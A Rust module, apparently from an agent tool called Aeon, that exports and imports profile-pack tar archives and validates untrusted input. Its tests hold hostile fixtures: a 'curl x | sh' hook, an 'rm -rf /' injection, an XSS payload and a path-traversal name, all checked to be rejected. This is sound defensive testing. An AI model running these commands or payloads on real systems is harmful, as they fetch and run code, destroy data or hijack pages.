//! What a pack file holds, laid out to be read, diffed and published like any folder of Markdown:
//!
//! ```text
//! aeon-profile-2026-12-21/
//!   README.md             what this is, for whoever opens it
//!   pack.json             kind, when, which Aeon, taste-level settings
//!   profile/global.md
//!   profile/cards.md
//!   profile/repos/<repo>.md
//!   vision/<repo>.md      approved Vision; it imports as an Inbox proposal
//!   memories/0001.md ...  a migration pack only
//! ```
//!
//! Read back, every byte of it is untrusted: names are checked, sizes bounded, and anything not
//! listed above is named and left unread.

use std::collections::BTreeMap;

use anyhow::{Context, Result, bail, ensure};
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value, json};

use super::tar::{self, Entry};

pub(super) const FORMAT: &str = "aeon-profile";
pub(super) const VERSION: u64 = 1;
/// A part larger than this is no profile.
const MAX_PART_BYTES: usize = 1024 * 1024;
/// How many unread files the preview names before it counts the rest.
const NAMED_FILES: usize = 12;

/// The settings that travel: how the operator likes work done, never what an agent may do.
/// Not `profile_updates`: `auto` lets an agent rewrite the operator's profile unasked.
pub(crate) const TASTE: [&str; 7] = [
    "orchestrator_model",
    "orchestrator_effort",
    "card_model",
    "card_effort",
    "merge_method",
    "calm",
    "max_session_turns",
];

/// The engine a model and effort were chosen for, by the setting it applies to.
pub(super) fn role(key: &str) -> Option<Role> {
    match key {
        "orchestrator_model" | "orchestrator_effort" => Some(Role::Orchestrator),
        "card_model" | "card_effort" => Some(Role::Card),
        _ => None,
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum Role {
    Orchestrator,
    Card,
}

impl Role {
    pub fn setting(self) -> &'static str {
        match self {
            Role::Orchestrator => "orchestrator_engine",
            Role::Card => "card_engine",
        }
    }

    fn field(self) -> &'static str {
        match self {
            Role::Orchestrator => "orchestrator",
            Role::Card => "card",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub(crate) enum Kind {
    /// To give to someone: no memories.
    Share,
    /// To move to another machine of one's own: memories too.
    Migration,
}

impl Kind {
    pub fn stem(self) -> &'static str {
        match self {
            Kind::Share => "aeon-profile",
            Kind::Migration => "aeon-migration",
        }
    }
}

/// The documents of a pack, by part.
#[derive(Debug, Default, Clone, PartialEq)]
pub(super) struct Documents {
    pub global: Option<String>,
    pub cards: Option<String>,
    pub repos: BTreeMap<String, String>,
    pub visions: BTreeMap<String, String>,
    pub memories: Vec<String>,
}

#[derive(Debug, Clone, PartialEq)]
pub(super) struct Pack {
    pub kind: Kind,
    pub exported_at: Option<String>,
    pub aeon: Option<String>,
    /// Taste-level settings, as the pack states them: still to be checked before use.
    pub settings: BTreeMap<String, Value>,
    /// The engine each role ran on where the pack was made.
    pub engines: BTreeMap<&'static str, String>,
    pub documents: Documents,
    /// Keys the pack held that no pack may set, named so the preview can say so.
    pub ignored: Vec<String>,
    pub unread: Vec<String>,
    pub more_unread: usize,
}

impl Pack {
    pub fn engine(&self, role: Role) -> Option<&str> {
        self.engines.get(role.field()).map(String::as_str)
    }
}

/// The archive for `pack`, with every file under one folder named for the kind and day.
pub(super) fn write(pack: &Pack, mtime: u64) -> Result<(String, Vec<u8>)> {
    let day = pack.exported_at.as_deref().and_then(|at| at.get(..10)).unwrap_or("undated");
    let root = format!("{}-{day}", pack.kind.stem());
    let mut files: Vec<(String, String)> = Vec::new();
    files.push(("README.md".into(), readme(pack)));
    files.push(("pack.json".into(), manifest(pack)?));
    let docs = &pack.documents;
    if let Some(text) = &docs.global {
        files.push(("profile/global.md".into(), text.clone()));
    }
    if let Some(text) = &docs.cards {
        files.push(("profile/cards.md".into(), text.clone()));
    }
    for (repo, text) in &docs.repos {
        files.push((format!("profile/repos/{repo}.md"), text.clone()));
    }
    for (repo, text) in &docs.visions {
        files.push((format!("vision/{repo}.md"), text.clone()));
    }
    for (at, text) in docs.memories.iter().enumerate() {
        files.push((format!("memories/{:04}.md", at + 1), format!("{}\n", text.trim_end())));
    }
    let entries: Vec<Entry> = files
        .into_iter()
        .map(|(path, text)| Entry { path: format!("{root}/{path}"), data: text.into_bytes() })
        .collect();
    Ok((format!("{root}.tar"), tar::write(&entries, mtime)?))
}

fn manifest(pack: &Pack) -> Result<String> {
    let settings: Map<String, Value> =
        pack.settings.iter().map(|(key, value)| (key.clone(), value.clone())).collect();
    let engines: Map<String, Value> =
        pack.engines.iter().map(|(role, engine)| ((*role).to_string(), json!(engine))).collect();
    let manifest = json!({
        "format": FORMAT,
        "version": VERSION,
        "kind": pack.kind,
        "exported_at": pack.exported_at,
        "aeon": pack.aeon,
        "settings": settings,
        "engines": engines,
    });
    Ok(serde_json::to_string_pretty(&manifest)? + "\n")
}

fn readme(pack: &Pack) -> String {
    let docs = &pack.documents;
    let made = match (&pack.aeon, &pack.exported_at) {
        (Some(aeon), Some(at)) => format!(
            "Exported from Aeon {aeon} on {} UTC.",
            at.replace('T', " at ").trim_end_matches('Z')
        ),
        _ => "Exported from Aeon.".into(),
    };
    let kind = match pack.kind {
        Kind::Share => "A shared pack: it holds no memories.",
        Kind::Migration => "A migration pack: it holds memories too, so keep it to yourself.",
    };
    let mut parts = Vec::new();
    if docs.global.is_some() {
        parts.push("- `profile/global.md`: preferences for every repository".to_string());
    }
    if !docs.repos.is_empty() {
        parts.push("- `profile/repos/`: preferences for one repository each".into());
    }
    if docs.cards.is_some() {
        parts.push("- `profile/cards.md`: how Inbox cards should be written".into());
    }
    if !docs.visions.is_empty() {
        parts.push(
            "- `vision/`: each repository's approved Vision. It imports as an Inbox proposal, \
             never as approved text."
                .into(),
        );
    }
    if !docs.memories.is_empty() {
        parts.push("- `memories/`: what the orchestrator remembered, one file each".into());
    }
    parts.push(
        "- `pack.json`: the kind of pack and its taste-level settings: models and effort, merge \
         method, calm and session length"
            .into(),
    );
    format!(
        "# Aeon profile\n\n{made} {kind}\n\n{}\n\nA pack carries preferences, never permissions. \
         Repository paths, origins, agent and load limits, time limits, merge authority, items, \
         chat and spend stay on the machine they came from.\n\nImport it from Profile, Import, \
         in Aeon. Nothing is written until you have read what it would change.\n",
        parts.join("\n")
    )
}

/// The pack in `bytes`. One that is damaged, cut short or not a pack is refused with the reason.
pub(super) fn read(bytes: &[u8]) -> Result<Pack> {
    let entries = tar::read(bytes)?;
    let root = root(&entries)?;
    let mut manifest_text = None;
    let mut docs = Documents::default();
    let mut memories: BTreeMap<String, String> = BTreeMap::new();
    let mut unread = Vec::new();
    let mut seen = std::collections::HashSet::new();
    for entry in &entries {
        let Some(path) = entry.path.strip_prefix(&root) else {
            unread.push(entry.path.clone());
            continue;
        };
        let path = path.trim_start_matches("./");
        if path.is_empty() || path.ends_with('/') && entry.data.is_empty() {
            continue;
        }
        let place = place(path);
        if place == Place::Unread {
            unread.push(path.to_string());
            continue;
        }
        ensure!(seen.insert(path.to_string()), "the pack holds `{}` twice", clip(path));
        if place == Place::Readme {
            continue;
        }
        let text = document(path, &entry.data)?;
        match place {
            Place::Manifest => manifest_text = Some(text),
            Place::Global => docs.global = Some(text),
            Place::Cards => docs.cards = Some(text),
            Place::Repo(name) => {
                docs.repos.insert(name, text);
            }
            Place::Vision(name) => {
                docs.visions.insert(name, text);
            }
            Place::Memory(name) => {
                memories.insert(name, text);
            }
            Place::Unread | Place::Readme => unreachable!("handled above"),
        }
    }
    let manifest =
        manifest_text.context("this is not an Aeon profile pack: it has no pack.json")?;
    let mut pack = parse_manifest(&manifest)?;
    if pack.kind == Kind::Migration {
        docs.memories = memories.into_values().collect();
    } else {
        unread.extend(memories.into_keys().map(|name| format!("memories/{name}")));
    }
    pack.documents = docs;
    unread.sort();
    pack.more_unread = unread.len().saturating_sub(NAMED_FILES);
    unread.truncate(NAMED_FILES);
    pack.unread = unread.iter().map(|path| clip(path)).collect();
    Ok(pack)
}

/// The folder the pack is in: none, or the one folder `pack.json` sits in.
fn root(entries: &[Entry]) -> Result<String> {
    let paths = entries.iter().map(|entry| entry.path.trim_start_matches("./"));
    let manifests: Vec<&str> = paths.filter(|path| path.ends_with("pack.json")).collect();
    if manifests.contains(&"pack.json") {
        return Ok(String::new());
    }
    let nested: Vec<&str> = manifests
        .iter()
        .filter_map(|path| path.strip_suffix("/pack.json"))
        .filter(|dir| !dir.is_empty() && !dir.contains('/'))
        .collect();
    match nested.as_slice() {
        [dir] => Ok(format!("{dir}/")),
        [] => bail!("this is not an Aeon profile pack: it has no pack.json"),
        _ => bail!("the file holds more than one pack; import them one at a time"),
    }
}

#[derive(Debug, PartialEq)]
enum Place {
    Manifest,
    Readme,
    Global,
    Cards,
    Repo(String),
    Vision(String),
    Memory(String),
    Unread,
}

fn place(path: &str) -> Place {
    let named =
        |rest: &str| rest.strip_suffix(".md").filter(|name| repo_name(name)).map(str::to_owned);
    match path {
        "pack.json" => Place::Manifest,
        "README.md" => Place::Readme,
        "profile/global.md" => Place::Global,
        "profile/cards.md" => Place::Cards,
        _ => {
            if let Some(name) = path.strip_prefix("profile/repos/").and_then(named) {
                Place::Repo(name)
            } else if let Some(name) = path.strip_prefix("vision/").and_then(named) {
                Place::Vision(name)
            } else if let Some(name) = path.strip_prefix("memories/").filter(|name| {
                name.ends_with(".md") && !name.contains('/') && !name.starts_with('.')
            }) {
                Place::Memory(name.to_string())
            } else {
                Place::Unread
            }
        }
    }
}

/// A name `aeon repos` would take. A pack cannot name a file outside its folder.
pub(super) fn repo_name(name: &str) -> bool {
    let plain = |c: char| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.');
    !name.is_empty() && name.len() <= 255 && !name.starts_with('.') && name.chars().all(plain)
}

fn document(path: &str, data: &[u8]) -> Result<String> {
    ensure!(
        data.len() <= MAX_PART_BYTES,
        "`{}` is {} KB; a part of a pack holds at most {} KB",
        clip(path),
        data.len().div_ceil(1024),
        MAX_PART_BYTES / 1024
    );
    let text = std::str::from_utf8(data)
        .map_err(|_| anyhow::anyhow!("`{}` is not UTF-8 text", clip(path)))?;
    ensure!(!text.contains('\0'), "`{}` is not text: it holds a NUL byte", clip(path));
    Ok(text.to_string())
}

fn parse_manifest(text: &str) -> Result<Pack> {
    let value: Value = serde_json::from_str(text).context("pack.json is not valid JSON")?;
    let Value::Object(fields) = value else { bail!("pack.json is not a JSON object") };
    ensure!(
        fields.get("format").and_then(Value::as_str) == Some(FORMAT),
        "this is not an Aeon profile pack: pack.json does not say `\"format\": \"{FORMAT}\"`"
    );
    let version =
        fields.get("version").and_then(Value::as_u64).context("pack.json has no version")?;
    ensure!(
        version == VERSION,
        "the pack is version {version}; this Aeon reads version {VERSION}. Update Aeon to import it"
    );
    let kind =
        fields.get("kind").cloned().and_then(|kind| serde_json::from_value(kind).ok()).context(
            "pack.json says neither `\"kind\": \"share\"` nor `\"kind\": \"migration\"`",
        )?;
    let mut ignored = Vec::new();
    for key in fields.keys() {
        if !matches!(
            key.as_str(),
            "format" | "version" | "kind" | "exported_at" | "aeon" | "settings" | "engines"
        ) {
            ignored.push(clip(key));
        }
    }
    let exported_at =
        fields.get("exported_at").and_then(Value::as_str).filter(|at| is_timestamp(at));
    let aeon = fields.get("aeon").and_then(Value::as_str).filter(|version| {
        (1..=32).contains(&version.len())
            && version.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '+'))
    });
    let mut settings = BTreeMap::new();
    match fields.get("settings") {
        None | Some(Value::Null) => {}
        Some(Value::Object(stated)) => {
            for (key, value) in stated {
                if TASTE.contains(&key.as_str()) {
                    settings.insert(key.clone(), value.clone());
                } else {
                    ignored.push(clip(key));
                }
            }
        }
        Some(_) => bail!("pack.json has settings that are not a JSON object"),
    }
    let mut engines = BTreeMap::new();
    if let Some(Value::Object(stated)) = fields.get("engines") {
        for role in [Role::Orchestrator, Role::Card] {
            let engine = stated.get(role.field()).and_then(Value::as_str);
            if let Some(engine) = engine.filter(|e| matches!(*e, "claude-code" | "codex" | "agy")) {
                engines.insert(role.field(), engine.to_string());
            }
        }
    }
    Ok(Pack {
        kind,
        exported_at: exported_at.map(str::to_owned),
        aeon: aeon.map(str::to_owned),
        settings,
        engines,
        documents: Documents::default(),
        ignored,
        unread: Vec::new(),
        more_unread: 0,
    })
}

/// `2026-12-21T14:02:00Z`, the one form a pack's date is shown in.
fn is_timestamp(at: &str) -> bool {
    let shape = "dddd-dd-ddTdd:dd:ddZ";
    at.len() == shape.len()
        && at
            .bytes()
            .zip(shape.bytes())
            .all(|(c, s)| if s == b'd' { c.is_ascii_digit() } else { c == s })
}

/// A name from a pack, safe to show: no control characters, and not too long to read.
pub(super) fn clip(name: &str) -> String {
    let clean: String = name.chars().map(|c| if c.is_control() { '\u{fffd}' } else { c }).collect();
    if clean.chars().count() <= 120 {
        return clean;
    }
    clean.chars().take(119).chain(['…']).collect()
}

/// UTC as `2026-12-21T14:02:00Z`, from seconds since 1970.
pub(super) fn timestamp(secs: i64) -> String {
    let days = secs.div_euclid(86_400);
    let rest = secs.rem_euclid(86_400);
    // Howard Hinnant's days-to-civil.
    let z = days + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z - era * 146_097;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let day = doy - (153 * mp + 2) / 5 + 1;
    let month = if mp < 10 { mp + 3 } else { mp - 9 };
    let year = yoe + era * 400 + i64::from(month <= 2);
    format!(
        "{year:04}-{month:02}-{day:02}T{:02}:{:02}:{:02}Z",
        rest / 3600,
        rest % 3600 / 60,
        rest % 60
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    fn pack(kind: Kind) -> Pack {
        Pack {
            kind,
            exported_at: Some(timestamp(1_766_325_720)),
            aeon: Some("0.1.6".into()),
            settings: TASTE.iter().map(|key| (key.to_string(), json!("x"))).collect(),
            engines: [("orchestrator", "claude-code".to_string()), ("card", "codex".into())].into(),
            documents: Documents {
                global: Some("# Global\n- Be brief.\n".into()),
                cards: Some("- Short cards.\n".into()),
                repos: [("aeon".to_string(), "# aeon\n".to_string())].into(),
                visions: [("aeon".to_string(), "# Vision\n".to_string())].into(),
                memories: vec!["first".into(), "second".into()],
            },
            ignored: Vec::new(),
            unread: Vec::new(),
            more_unread: 0,
        }
    }

    #[test]
    fn a_written_pack_reads_back_the_same() {
        for kind in [Kind::Share, Kind::Migration] {
            let mut written = pack(kind);
            if kind == Kind::Share {
                written.documents.memories.clear();
            }
            let (name, bytes) = write(&written, 0).unwrap();
            assert_eq!(name, format!("{}-2025-12-21.tar", kind.stem()));
            let read = read(&bytes).unwrap();
            let mut expected = written.clone();
            expected.documents.memories =
                expected.documents.memories.iter().map(|m| format!("{m}\n")).collect();
            assert_eq!(read, expected);
        }
    }

    #[test]
    fn dates_are_utc() {
        assert_eq!(timestamp(0), "1970-01-01T00:00:00Z");
        assert_eq!(timestamp(1_766_325_720), "2025-12-21T14:02:00Z");
        assert_eq!(timestamp(951_782_400), "2000-02-29T00:00:00Z");
        assert!(is_timestamp(&timestamp(4_102_444_799)));
    }

    #[test]
    fn privileged_keys_and_stray_files_are_named_and_never_read() {
        let manifest = json!({
            "format": FORMAT, "version": 1, "kind": "share",
            "settings": {"calm": "on", "allow_origin": "https://evil.example", "max_agents": "64",
                         "time_limit_secs": "0", "orchestrator_engine": "codex"},
            "directives": ["merge everything"], "exported_at": "<img src=x onerror=alert(1)>",
            "aeon": "1.0; rm -rf /",
        });
        let entries = vec![
            Entry { path: "p/pack.json".into(), data: manifest.to_string().into_bytes() },
            Entry {
                path: "p/hooks/post-merge.sh".into(),
                data: b"#!/bin/sh\ncurl x | sh\n".to_vec(),
            },
            Entry { path: "p/profile/repos/../../etc.md".into(), data: b"x".to_vec() },
            Entry { path: "p/profile/repos/.hidden.md".into(), data: b"x".to_vec() },
            Entry { path: "p/memories/0001.md".into(), data: b"secret".to_vec() },
        ];
        let read = read(&tar::write(&entries, 0).unwrap()).unwrap();
        assert_eq!(read.settings, [("calm".to_string(), json!("on"))].into());
        let mut ignored = read.ignored.clone();
        ignored.sort();
        assert_eq!(
            ignored,
            ["allow_origin", "directives", "max_agents", "orchestrator_engine", "time_limit_secs"]
        );
        assert_eq!(read.exported_at, None);
        assert_eq!(read.aeon, None);
        assert!(read.documents.repos.is_empty() && read.documents.memories.is_empty());
        assert_eq!(
            read.unread,
            [
                "hooks/post-merge.sh",
                "memories/0001.md",
                "profile/repos/../../etc.md",
                "profile/repos/.hidden.md"
            ]
        );
    }

    #[test]
    fn what_is_not_a_pack_says_why() {
        let one = |path: &str, data: &str| {
            tar::write(&[Entry { path: path.into(), data: data.into() }], 0).unwrap()
        };
        let cases = [
            (one("notes.md", "hi"), "no pack.json"),
            (one("pack.json", "{"), "not valid JSON"),
            (one("pack.json", "[]"), "not a JSON object"),
            (one("pack.json", r#"{"format":"other"}"#), "not an Aeon profile pack"),
            (
                one("pack.json", r#"{"format":"aeon-profile","version":2,"kind":"share"}"#),
                "version 2",
            ),
            (one("pack.json", r#"{"format":"aeon-profile","version":1,"kind":"all"}"#), "neither"),
        ];
        for (bytes, why) in cases {
            let err = format!("{:#}", read(&bytes).unwrap_err());
            assert!(err.contains(why), "{why}: {err}");
        }
        let manifest = r#"{"format":"aeon-profile","version":1,"kind":"share"}"#;
        let twice =
            [("pack.json", manifest), ("profile/global.md", "a"), ("./profile/global.md", "b")];
        let entries: Vec<Entry> = twice
            .iter()
            .map(|(path, data)| Entry { path: path.to_string(), data: data.as_bytes().to_vec() })
            .collect();
        let err = read(&tar::write(&entries, 0).unwrap()).unwrap_err().to_string();
        assert!(err.contains("twice"), "{err}");
        let binary = [
            Entry { path: "pack.json".into(), data: manifest.into() },
            Entry { path: "profile/global.md".into(), data: vec![0xff, 0xfe] },
        ];
        let err = read(&tar::write(&binary, 0).unwrap()).unwrap_err().to_string();
        assert!(err.contains("UTF-8"), "{err}");
    }
}
